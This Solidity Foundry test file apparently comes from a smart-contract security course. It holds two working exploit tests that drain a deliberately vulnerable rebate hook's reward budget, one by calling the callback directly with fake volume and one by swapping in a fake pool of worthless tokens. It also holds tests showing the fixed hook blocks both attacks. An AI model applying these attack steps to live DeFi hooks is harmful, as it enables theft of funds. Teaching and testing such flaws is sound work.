// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {MockERC20} from "../../src/common/MockERC20.sol";
import {MockPoolManager, PoolKey} from "../../src/08-hook-access-control/MockPoolManager.sol";
import {VulnerableRebateHook} from "../../src/08-hook-access-control/VulnerableRebateHook.sol";
import {FixedRebateHook} from "../../src/08-hook-access-control/FixedRebateHook.sol";

contract HookAccessControlTest is Test {
    MockPoolManager internal manager;
    MockERC20 internal reward;
    MockERC20 internal weth;
    MockERC20 internal usdc;
    address internal hookOwner = makeAddr("hookOwner");
    address internal attacker = makeAddr("attacker");
    address internal trader = makeAddr("trader");

    uint256 internal constant REWARD_BUDGET = 100_000 ether;

    function setUp() public {
        manager = new MockPoolManager();
        reward = new MockERC20("Reward", "RWD", 18);
        weth = new MockERC20("WETH", "WETH", 18);
        usdc = new MockERC20("USDC", "USDC", 6);
    }

    function _key(address a, address b, address hook) internal pure returns (PoolKey memory) {
        return PoolKey({currency0: a, currency1: b, fee: 3000, hooks: hook});
    }

    // ---------------------------------------------------------------- vulnerable

    function test_exploit_directHookCall_drainsRewards() public {
        VulnerableRebateHook hook = new VulnerableRebateHook(address(manager), reward);
        reward.mint(address(hook), REWARD_BUDGET);
        PoolKey memory key = _key(address(weth), address(usdc), address(hook));
        manager.initialize(key);

        // No swap ever happens: the attacker calls the callback itself with fake volume.
        vm.prank(attacker);
        hook.afterSwap(attacker, key, type(int128).max, abi.encode(attacker));

        assertEq(reward.balanceOf(attacker), REWARD_BUDGET, "entire rebate budget stolen");
    }

    function test_exploit_fakePool_farmsRewardsThroughManager() public {
        VulnerableRebateHook hook = new VulnerableRebateHook(address(manager), reward);
        reward.mint(address(hook), REWARD_BUDGET);

        // Even if the hook DID check msg.sender, pool creation is permissionless: the attacker
        // mints two worthless tokens, creates a pool using this hook, and "trades" in it.
        vm.startPrank(attacker);
        MockERC20 fakeA = new MockERC20("Fake A", "FA", 18);
        MockERC20 fakeB = new MockERC20("Fake B", "FB", 18);
        PoolKey memory fakeKey = _key(address(fakeA), address(fakeB), address(hook));
        manager.initialize(fakeKey);
        manager.swap(fakeKey, 1e27, abi.encode(attacker));
        vm.stopPrank();

        // 0.1% of 1e27 = 1e24 > budget, so the whole 100k reward budget is paid out.
        assertEq(reward.balanceOf(attacker), REWARD_BUDGET, "budget farmed with worthless volume");
    }

    // ---------------------------------------------------------------- fixed

    function _deployFixed() internal returns (FixedRebateHook hook, PoolKey memory key) {
        hook = new FixedRebateHook(address(manager), reward, hookOwner);
        reward.mint(address(hook), REWARD_BUDGET);
        key = _key(address(weth), address(usdc), address(hook));
        vm.prank(hookOwner);
        manager.initialize(key);
    }

    function test_fix_directHookCallReverts() public {
        (FixedRebateHook hook, PoolKey memory key) = _deployFixed();
        vm.prank(attacker);
        vm.expectRevert(FixedRebateHook.NotPoolManager.selector);
        hook.afterSwap(attacker, key, type(int128).max, abi.encode(attacker));
    }

    function test_fix_fakePoolCannotUseHook() public {
        (FixedRebateHook hook,) = _deployFixed();
        vm.startPrank(attacker);
        MockERC20 fakeA = new MockERC20("Fake A", "FA", 18);
        MockERC20 fakeB = new MockERC20("Fake B", "FB", 18);
        vm.expectRevert(FixedRebateHook.PoolNotAllowed.selector);
        manager.initialize(_key(address(fakeA), address(fakeB), address(hook)));
        vm.stopPrank();
    }

    function test_fix_legitSwapStillPaysRebate() public {
        (, PoolKey memory key) = _deployFixed();
        vm.prank(trader);
        manager.swap(key, 1_000 ether, abi.encode(trader));
        assertEq(reward.balanceOf(trader), 1 ether, "0.1% of 1,000");
    }
}
